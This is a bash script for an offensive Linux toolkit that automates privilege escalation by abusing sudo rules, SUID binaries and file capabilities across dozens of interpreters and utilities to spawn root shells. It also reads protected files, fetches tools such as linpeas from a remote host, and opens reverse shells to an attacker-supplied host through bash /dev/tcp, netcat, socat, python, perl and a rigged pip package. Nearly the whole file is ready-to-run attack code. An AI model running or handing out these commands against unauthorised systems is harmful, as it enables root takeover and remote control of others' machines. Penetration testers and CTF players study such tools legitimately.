#!/bin/bash

VERSION="1.0.0"

CAPABILITIES=("cap_dac_read_search" "cap_dac_override" "cap_chown" "cap_setuid")
CAP_DESCRIPTION=(
    "File reads! Available!"
    "Privileged ownership change of any file."
    "Privileged permission change of any file."
    "CAP_SETUID! Privileged Binary execution! Available!"
)

function banner_logo() {
    echo -e "
\033[0;33m           ██████╗████████╗███████╗ ██████╗     ████████╗ ██████╗  ██████╗ ██╗     ██╗  ██╗██╗████████╗\033[0m
\033[0;33m          ██╔════╝╚══██╔══╝██╔════╝██╔═══██╗    ╚══██╔══╝██╔═══██╗██╔═══██╗██║     ██║ ██╔╝██║╚══██╔══╝\033[0m
\033[0;31m█████╗\033[0m    \033[0;33m██║  ███╗  ██║   █████╗  ██║   ██║       ██║   ██║   ██║██║   ██║██║     █████╔╝ ██║   ██║\033[0m       \033[0;31m█████╗\033[0m
\033[0;31m╚════╝\033[0m    \033[0;33m██║   ██║  ██║   ██╔══╝  ██║   ██║       ██║   ██║   ██║██║   ██║██║     ██╔═██╗ ██║   ██║\033[0m       \033[0;31m╚════╝\033[0m
\033[0;33m          ╚██████╔╝  ██║   ██║     ╚██████╔╝       ██║   ╚██████╔╝╚██████╔╝███████╗██║  ██╗██║   ██║\033[0m
\033[0;33m           ╚═════╝   ╚═╝   ╚═╝      ╚═════╝        ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝╚═╝   ╚═╝\033[0m
" >&2
}

function usage() {
    banner_logo

    echo "Usage: ./$(basename "$0") [--bin <binary>] [--mode <operation mode>]"
    echo -e '\n\033[37;1mExample:\033[0m ./script -b "sudo python" -m rev_shell -h attacker.ip -p 443'
    echo -e '         ./script -b "/home/test/gdb" -m capabilities'
    echo -e '         ./script -b wget -m download -h 10.0.0.1 -p 8000 -f tools/linpeas.sh      # saves ./linpeas.sh'
    echo -e '         ./script -b wget -m download -h 10.0.0.1 -p 8000 -f tools/linpeas.sh > /tmp/lp.sh'

    echo -e "\n ---------------------------------- [\033[37;1mMAIN ARGUMENTS\033[0m] ----------------------------------\n"
    echo -e "  -b/--bin <binary>                 Specify the path to the binary file for operation mode."
    echo -e "                                    You can customize the command and add prefixes like “sudo” in reverse shell and file_read modes\n"
    echo -e "  -f/--file                         [\033[31;1;3mfile_read\033[0m] path of the local file to read  |  [\033[31;1;3mdownload\033[0m] remote path to fetch"
    echo -e "  -m/--mode <Operating Mode>        Specify operation mode\n"
    echo -e " ---------------------------------- [\033[37;1mMAIN ARGUMENTS\033[0m] ----------------------------------\n"

    echo -e " ---------------------------------- [\033[37;1mOPERATION ARGUMENTS\033[0m] ---------------------------------- \n"
    echo -e "  -cSudo/--check_sudo               [\033[31;1;3msudo\033[0m] Check for executables allowed in sudo"
    echo -e "  -cC/--check_capabilities          [\033[31;1;3mcapabilities\033[0m] Find all the binaries with capabilities"
    echo -e "  -cSuid/--check_suid               [\033[31;1;3msuid\033[0m] Locate all binaries set with SUID (Set User Identification) permissions"
    echo -e "  -p/--rport                        [\033[31;1;3mrev_shell\033[0m/\033[31;1;3mdownload\033[0m] Remote Port (optional for download)"
    echo -e "  -h/--rhost                        [\033[31;1;3mrev_shell\033[0m/\033[31;1;3mdownload\033[0m] Remote Host (download source host)\n"
    echo -e " ---------------------------------- [\033[37;1mOPERATION ARGUMENTS\033[0m] ---------------------------------- \n"

    echo -e "  --help                            Show Help Message (or run with no arguments)"
    echo -e " Operation Modes => [\033[31;1msudo, \033[31;1mcapabilities\033[0m, \033[31;1msuid\033[0m, \033[31;1mrev_shell\033[0m, \033[31;1mfile_read\033[0m, \033[31;1mdownload\033[0m]\n"

    echo -e " \033[37;1mVersion:\033[0m ${VERSION}\n"

    exit 1
}

function mode_prefix() {
    case $1 in
        sudobin|sudo|SUDO) echo "sudo" ;;
        bincap|cap|capabilities) echo "cap"  ;;
        fileread|read|file_read) echo "read" ;;
        suidbin|suid|SUID) echo "suid" ;;
        rev_shell|reverse_shell|shell|revshell)  echo "rev"  ;;
        download|dl) echo "download" ;;
        *) return 1 ;;
    esac
}

function mode_catalog() {
    declare -F | awk '{print $3}' | sed -n "s/^${1}_//p" | sort -u
}

# ───────────────────────────────── sudo ─────────────────────────────────────
sudo_awk()       { sudo $1 'BEGIN {system("/bin/sh")}'; }
sudo_ash()       { sudo $1; }
sudo_bash()      { sudo $1; }
sudo_pkexec()    { sudo $1 /bin/sh; }
sudo_csh()       { sudo $1; }
sudo_chroot()    { sudo $1 /; }
sudo_socat()     { sudo $1 stdin exec:/bin/sh; }
sudo_dash()      { sudo $1; }
sudo_ed()        { printf "[\033[0;31m*\033[0m] Execute:\n\033[0;36msudo ed\033[0m\n\033[0;36m!/bin/sh\033[0m\n"; }
sudo_env()       { sudo $1 /bin/sh; }
sudo_expect()    { sudo $1 -c 'spawn /bin/sh;interact'; }
sudo_choom()     { sudo $1 -n 0 /bin/sh; }
sudo_vi()        { sudo $1 -c ':!/bin/sh' /dev/null; }
sudo_vim()       { sudo $1 -c ':!/bin/sh'; }
sudo_lua()       { sudo $1 -e 'os.execute("/bin/sh")'; }
sudo_ssh()       { sudo $1 -o ProxyCommand=';sh 0<&2 1>&2' x; }
sudo_apt()       { sudo $1 update -o APT::Update::Pre-Invoke::=/bin/sh; }
sudo_git()       { local tf; tf=$(mktemp -d); ln -s /bin/sh "$tf/git-x"; sudo $1 "--exec-path=$tf" x; }
sudo_find()      { sudo $1 . -exec /bin/sh \; -quit; }
sudo_ftp()       { printf "[\033[0;31m*\033[0m] Execute:\n\033[0;36msudo ftp\033[0m\n\033[0;36m!/bin/sh\033[0m\n"; }
sudo_perl()      { sudo $1 -e 'exec "/bin/sh";'; }
sudo_script()    { sudo $1 -q /dev/null; }
sudo_gcc()       { sudo $1 -wrapper /bin/sh,-s .; }
sudo_cp()        { sudo $1 /bin/sh /bin/cp; sudo $1; }
sudo_at()        { echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" | sudo $1 now; tail -f /dev/null; }
sudo_mount()     { sudo $1 -o bind /bin/sh /bin/mount; sudo $1; }
sudo_make()      { local COMMAND='/bin/sh'; sudo $1 -s --eval=$'x:\n\t-'"$COMMAND"; }
sudo_node()      { sudo $1 -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'; }
sudo_pexec()     { sudo $1 /bin/sh; }
sudo_ruby()      { sudo $1 -e 'exec "/bin/sh"'; }
sudo_python()    { sudo $1 -c 'import os; os.system("/bin/sh")'; }
sudo_python3()   { sudo_python "$@"; }
sudo_python2.7() { sudo_python "$@"; }
sudo_sudo()      { sudo $1 /bin/sh; }
sudo_tmux()      { sudo $1; }
sudo_pip()       { local TF; TF=$(mktemp -d); echo "import os; os.execl('/bin/sh', 'sh', '-c', 'sh <$(tty) >$(tty) 2>$(tty)')" > "$TF/setup.py"; sudo $1 install "$TF"; }
sudo_pip3()      { sudo_pip "$@"; }
sudo_php()       { sudo $1 -r "system('/bin/sh');"; }

# ───────────────────────────── capabilities ─────────────────────────────────
cap_gdb()        { $1 -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit; }
cap_node()       { $1 -e 'process.setuid(0); require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'; }
cap_perl()       { $1 -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'; }
cap_python()     { $1 -c 'import os; os.setuid(0); os.system("/bin/sh")'; }
cap_python3()    { cap_python "$@"; }
cap_python2.7()  { cap_python "$@"; }
cap_php()        { $1 -r "posix_setuid(0); system('/bin/sh');"; }
cap_ruby()       { $1 -e 'Process::Sys.setuid(0); exec "/bin/sh"'; }
cap_vim()        { $1 -c ':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'; }
cap_rview()      { cap_vim "$@"; }
cap_rvim()       { cap_vim "$@"; }
cap_view()       { cap_vim "$@"; }
cap_vimdiff()    { cap_vim "$@"; }

# ───────────────────────────────── file_read ────────────────────────────────
read_gdb()       { $1 -nx -ex "python print(open('$2').read())" -ex quit; }
read_ruby()      { $1 -e "puts File.read('$2')"; }
read_python()    { $1 -c "print(open('$2').read())"; }
read_python3()   { read_python "$@"; }
read_python2.7() { read_python "$@"; }
read_perl()      { $1 -ne "print" "$2"; }
read_vim()       { $1 -es -u NONE -c '%print' -c 'qa!' "$2"; }
read_base32()    { $1 "$2" | $1 --decode; }
read_awk()       { $1 '//' "$2"; }
read_base58()    { $1 "$2" | $1 --decode; }
read_base64()    { $1 "$2" | $1 --decode; }
read_arp()       { $1 -v -f "$2"; }
read_bash()      { $1 -c 'echo "$(<"$1")"' bash "$2"; }
read_cat()       { $1 "$2"; }
read_look()      { $1 '' "$2"; }
read_curl()      { $1 "file://$2"; }
read_dig()       { $1 -f "$2"; }
read_gcc()       { $1 -x c -E "$2"; }
read_git()       { $1 diff /dev/null "$2"; }
read_more()      { $1 "$2"; }
read_neofetch()  { $1 --ascii "$2"; }
read_openvpn()   { $1 --config "$2"; }
read_sed()       { $1 '' "$2"; }
read_cp()        { $1 "$2" /dev/stdout; }

# ───────────────────────────────── download ────────────────────────────────
download_curl()         { $1 -f "$2"; }
download_wget()         { $1 -qO- "$2"; }
download_php()          { $1 -r 'echo file_get_contents($argv[1]);' "$2"; }
download_ruby()         { $1 -e 'require "open-uri"; IO.copy_stream(URI.open(ARGV[0]), $stdout)' "$2"; }
download_node()         { $1 -e 'require("http").get(process.argv[1], r => r.pipe(process.stdout))' "$2"; }
download_python()       { $1 -c '
import sys
try: import urllib.request as u
except ImportError: import urllib2 as u
o = sys.stdout; getattr(o, "buffer", o).write(u.urlopen(sys.argv[1]).read())' "$2"; }
download_python3()      { download_python "$@"; }
download_python2.7()    { download_python "$@"; }
download_perl()         { $1 -MIO::Socket::INET -e '
    my ($h, $p, $f) = @ARGV;
    my $s = IO::Socket::INET->new(PeerAddr => $h, PeerPort => $p, Proto => "tcp") or die "$!";
    print $s "GET /$f HTTP/1.0\r\nHost: $h\r\nConnection: close\r\n\r\n";
    while (my $l = <$s>) { last if $l eq "\r\n" }
    local $/; print <$s>;' "$3" "${4:-80}" "$5"; }
download_bash()         { $1 -c '
    exec 3<>"/dev/tcp/$1/$2" || exit 1
    printf "GET /%s HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n" "$3" "$1" >&3
    while IFS= read -r line <&3; do [ "$line" = "$(printf "\r")" ] && break; done
    cat <&3' bash "$3" "${4:-80}" "$5"; }

# ───────────────────────────────── rev_shell ────────────────────────────────
rev_busybox()    { $1 nc -e /bin/sh "$2" "$3"; }
rev_bash()       { export RHOST="$2" RPORT="$3"; $1 -c 'exec bash -i &>/dev/tcp/$RHOST/$RPORT <&1'; }
rev_nc()         { $1 -e /bin/sh "$2" "$3"; }
rev_perl()       { export RHOST="$2" RPORT="$3"; $1 -e 'use Socket;$i=$ENV{"RHOST"};$p=$ENV{"RPORT"};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("sh -i");};'; }
rev_php()        { export RHOST="$2" RPORT="$3"; $1 -r '$sock=fsockopen(getenv("RHOST"),getenv("RPORT"));exec("/bin/sh -i <&3 >&3 2>&3");'; }
rev_pip() {
    export RHOST="$2"
    export RPORT="${3//[[:space:]]/}"
    local TF; TF=$(mktemp -d)
    echo 'from setuptools import setup; setup(name="rshell", version="1.0", py_modules=["rshell"], entry_points={"console_scripts": ["rshell=rshell:main"]})' > "$TF/setup.py"
    printf 'import socket, os, pty\n\ndef main():\n    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n    s.connect(("%s", %s))\n    os.dup2(s.fileno(), 0)\n    os.dup2(s.fileno(), 1)\n    os.dup2(s.fileno(), 2)\n    pty.spawn("/bin/bash")\n\nif __name__ == "__main__":\n    main()\n' "$RHOST" "$RPORT" > "$TF/rshell.py"
    $1 install "$TF"
    export PATH="$PATH:$HOME/.local/bin"
    if [[ $1 == *"sudo"* ]]; then
        sudo rshell
    else
        rshell
    fi
}
rev_pip3()       { rev_pip "$@"; }
rev_socat()      { export RHOST="$2" RPORT="$3"; $1 tcp-connect:$2:$3 exec:/bin/sh,pty,stderr,setsid,sigint,sane; }
rev_telnet()     { local RHOST="$2" RPORT="$3" TF; TF=$(mktemp -u); mkfifo $TF && $1 $RHOST $RPORT 0<$TF | /bin/sh 1>$TF; }
rev_python()     { export RHOST="$2"; export RPORT=$(echo "$3" | tr -d '[:space:]'); $1 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'; }
rev_python3()    { rev_python "$@"; }
rev_python2.7()  { rev_python "$@"; }
rev_ksh()        { export RHOST="$2" RPORT="$3"; $1 -c 'ksh -i > /dev/tcp/$RHOST/$RPORT 2>&1 0>&1'; }
rev_gdb()        { export RHOST="$2" RPORT="$3"; $1 -nx -ex 'python import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")' -ex quit; }

# ───────────────────────────────── suid ─────────────────────────────────────
suid_ash()       { $1; }
suid_bash()      { $1 -p; }
suid_php()       { $1 -r "pcntl_exec('/bin/sh', ['-p']);"; }
suid_chroot()    { $1 / /bin/sh -p; }
suid_node()      { $1 -e 'require("child_process").spawn("/bin/sh", ["-p"], {stdio: [0, 1, 2]})'; }
suid_pexec()     { $1 /bin/sh -p; }
suid_csh()       { $1 -b; }
suid_dash()      { $1 -p; }
suid_python()    { $1 -c 'import os; os.execl("/bin/sh", "sh", "-p")'; }
suid_python3()   { suid_python "$@"; }
suid_python2.7() { suid_python "$@"; }
suid_env()       { $1 /bin/sh -p; }
suid_expect()    { $1 -c 'spawn /bin/sh -p;interact'; }
suid_vim()       { $1 -c ':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'; }
suid_rvim()      { suid_vim "$@"; }
suid_vimdiff()   { suid_vim "$@"; }
suid_make()      { local COMMAND='/bin/sh -p'; $1 -s --eval=$'x:\n\t-'"$COMMAND"; }
suid_find()      { $1 . -exec /bin/sh -p \; -quit; }
suid_choom()     { $1 -n 0 -- /bin/sh -p; }
suid_gdb()       { $1 -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit; }

# ──────────────────────────────────────────────────────────────────────────

function check_sudo() {
    local sudo_perms list_users
    sudo_perms=$(sudo -v 2>&1)
    list_users=$(awk -F: '$6 ~ /\/home/ {print $1}' /etc/passwd)

    if [[ $sudo_perms =~ "Sorry, user may not run sudo" ]]; then
        printf "[\033[0;31mX\033[0m] User does not have access to sudo privileges on the system\n"
        printf "[\033[0;32m->\033[0m] Try these other ones:\n%s\n" "$list_users"
        return 1
    else
        printf "[\033[0;32mOK!\033[0m] User has got sudo rights!\n"
    fi
}

function list_sudo_binaries() {
    local sudo_output executables executable_list
    check_sudo || return 1

    sudo_output=$(sudo -l 2>/dev/null)
    if [[ -z "$sudo_output" ]]; then
        printf "[\033[0;31mX\033[0m] Failed to retrieve sudo list.\n" >&2
        return 1
    fi

    executables=$(printf "%s\n" "$sudo_output" | grep -oP '(/[\w/]+)' | awk -F'/' '{print $NF}' | sort -u)
    mapfile -t executable_list < <(printf "%s\n" "$executables")

    printf "[\033[0;32m>>>\033[0m] Executables allowed by sudo:\n"
    for executable in "${executable_list[@]}"; do
        echo -e "\033[0;36m$executable\033[0m"
    done
}

function list_capabilities() {
    local file caps
    
    echo -e "\033[0;33m[+]\033[0m Available Capabilities!...\n"
    getcap -r / 2>/dev/null
    echo -e "\n\033[0;33m-------------------------------------------\033[0m\n"

    while IFS= read -r -d '' file; do
        caps=$(getcap "$file" 2>/dev/null)
        if [[ -n $caps ]]; then
            for i in "${!CAPABILITIES[@]}"; do
                if [[ $caps == *"${CAPABILITIES[$i]}"* ]]; then
                    echo -e "\033[1;37m$(basename "$file")\033[0m" "\033[1;36m${CAP_DESCRIPTION[$i]}\033[0m"
                fi
            done
        fi
    done < <(find / -type f -perm /u=x,g=x,o=x -print0 2>/dev/null)

    echo ""
}

function list_suid_binaries() {
    local supported=() found=() binary supported_binary

    echo -e "\033[0;33m[+]\033[0m Finding Existing SUID Binaries!...\n"
    echo -e "\033[0;33m-------------------------------------------\033[0m\n"
    find / -type f -perm -4000 2>/dev/null
    echo -e "\n\033[0;33m-------------------------------------------\033[0m\n"

    mapfile -t supported < <(mode_catalog suid)

    while IFS= read -r binary; do
        for supported_binary in "${supported[@]}"; do
            if [[ $binary == "$supported_binary" ]]; then
                found+=("$binary")
            fi
        done
    done < <(find / -perm -u=s -type f -exec basename {} \; 2>/dev/null)

    if [[ ${#found[@]} -gt 0 ]]; then
        echo -e "\033[1;36m[>]\033[0m Try These:  "
        printf "%s\n" "${found[@]}" | sort -u
        echo ""
    else
        echo -e "\033[0;31m[-]\033[0m No supported SUID binaries found.\n"
    fi
}

function run_exploit() {
    local binary="$1" operation_mode="$2" file="$3" rhost="$4" rport="$5"
    local prefix name fn url dest

    if [[ -z $operation_mode ]]; then
        echo -e "\033[0;31m[X]\033[0m Please select an operating mode => {sudo, SUID, capabilities, file_read, rev_shell, download}\n" >&2
        return 1
    fi

    if ! prefix=$(mode_prefix "$operation_mode"); then
        printf "\033[0;31m[X]\033[0m Unknown operation mode: %s => {sudo, SUID, capabilities, file_read, rev_shell, download}\n" "$operation_mode" >&2
        return 1
    fi

    if [[ $prefix == sudo && $binary =~ ^sudo[[:space:]] ]]; then
        printf "adding “sudo” is not necessary in this operation!\n" >&2
        binary="${binary#sudo }"
    fi

    name=$(basename "${binary#sudo }")
    fn="${prefix}_${name}"

    if ! declare -F "$fn" >/dev/null; then
        printf "\033[0;31m[X]\033[0m %s not supported in %s mode :( \nmaybe later\n" "$binary" "$operation_mode" >&2
        return 1
    fi

    if [[ $prefix == read && -z $file ]]; then
        echo -e "\033[0;31m[X]\033[0m Specify a file to read!\n" >&2
        return 1
    fi

    if [[ $prefix == download && ( -z $rhost || -z $file ) ]]; then
        echo -e "\033[0;31m[X]\033[0m download requires --rhost (source host) and --file (remote path)!\n" >&2
        return 1
    fi

    printf "\033[0;32m[!]\033[0m %s selected for %s mode!\n" "$binary" "$operation_mode" >&2
    printf "\033[0;32m[+]\033[0m Exploiting %s...\n" "$binary" >&2

    case $prefix in
        read) "$fn" "$binary" "$file" ;;
        rev) "$fn" "$binary" "$rhost" "$rport" ;;
        download) 
            url="http://$rhost${rport:+:$rport}/$file"
            if [[ -t 1 ]]; then
                dest=$(basename "$file")
                if [[ -e $dest ]]; then
                    printf "\033[0;31m[X]\033[0m ./%s already exists — remove it, or redirect with '> path' to choose where to save\n" "$dest" >&2
                    return 1
                fi
                local tmp; tmp=$(mktemp)
                if "$fn" "$binary" "$url" "$rhost" "$rport" "$file" > "$tmp"; then
                    mv "$tmp" "$dest"
                    printf "\033[0;32m[+]\033[0m Saved to ./%s\n" "$dest" >&2
                else
                    rm -f "$tmp"
                    printf "\033[0;31m[X]\033[0m Download failed, nothing saved\n" >&2
                    return 1
                fi
            else
                "$fn" "$binary" "$url" "$rhost" "$rport" "$file" || {
                    printf "\033[0;31m[X]\033[0m Download failed\n" >&2
                    return 1
                }
            fi ;;
        *) "$fn" "$binary" ;;
    esac
}

function parse_args() {
    local bin_mode="" mode="" file="" rhost="" rport="" suid_binaries=0 sudo_binaries=0 binary_capabilities=0 help=0 rc=0

    while [[ $# -gt 0 ]]; do
        case $1 in
            --bin|-b)
                if [[ -z $2 ]]; then
                    printf "Error: --bin requires an argument\n" >&2
                    break
                fi
                bin_mode=$2
                shift 2
                ;;
            -m|--mode)
                if [[ -z $2 ]]; then
                    printf "Error: -m/--mode requires an argument\n" >&2
                    break
                fi
                mode=$2
                shift 2
                ;;
            -f|--file)
                if [[ -z $2 ]]; then
                    printf "Error: -f/--file requires an argument\n" >&2
                    break
                fi
                file=$2
                shift 2
                ;;
             -h|--rhost)
                if [[ -z $2 ]]; then
                    printf "Error: --rhost requires an argument\n" >&2
                    break
                fi
                rhost=$2
                shift 2
                ;;
            -p|--rport)
                if [[ -z $2 ]]; then
                    printf "Error: --rport requires an argument\n" >&2
                    break
                fi
                rport=$2
                shift 2
                ;;
            -cSuid|--check_suid)
                suid_binaries=1
                shift
                ;;
            -cSudo|--check_sudo)
                sudo_binaries=1
                shift
                ;;
            -cC|--check_capabilities)
                binary_capabilities=1
                shift
                ;;
            --help)
                help=1
                shift
                ;;
            -*|--*)
                printf "Error: Unknown option %s\n\n" "$1" >&2
                usage
                ;;
            *)
                break
                ;;
        esac
    done

    if [[ -n $bin_mode ]]; then
        run_exploit "$bin_mode" "$mode" "$file" "$rhost" "$rport" || rc=$?
    fi

    if [[ $sudo_binaries -eq 1 ]]; then
        list_sudo_binaries || rc=$?
    fi

    if [[ $binary_capabilities -eq 1 ]]; then
        list_capabilities || rc=$?
    fi

    if [[ $suid_binaries -eq 1 ]]; then
        list_suid_binaries || rc=$?
    fi

    if [[ $help -eq 1 ]]; then
        usage
    fi

    return $rc
}

main() {
    if [[ $# -eq 0 ]]; then
        usage
    fi

    parse_args "$@"
}
main "$@"
